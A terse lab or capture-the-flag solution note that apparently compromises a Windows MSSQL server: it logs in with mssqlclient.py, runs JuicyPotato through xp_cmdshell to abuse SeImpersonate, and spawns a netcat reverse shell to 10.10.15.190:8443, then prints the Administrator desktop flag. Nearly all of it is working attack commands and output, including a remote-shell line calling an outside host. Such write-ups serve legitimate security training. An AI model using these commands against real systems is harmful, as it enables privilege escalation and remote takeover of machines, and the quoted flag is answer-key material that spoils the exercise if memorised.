```bash
mssqlclient.py sql_dev@10.129.43.43 -windows-auth
```

```bash
EXEC xp_cmdshell 'C:\tools\JuicyPotato.exe -l 53375 -p C:\Windows\System32\cmd.exe -a "/c C:\tools\nc.exe 10.10.15.190 8443 -e cmd.exe" -t *';
```

we get a reverse shell
```bash
C:\Users\Administrator\Desktop\SeImpersonate>type flag.txt
type flag.txt
F3ar_th3_p0tato!
```
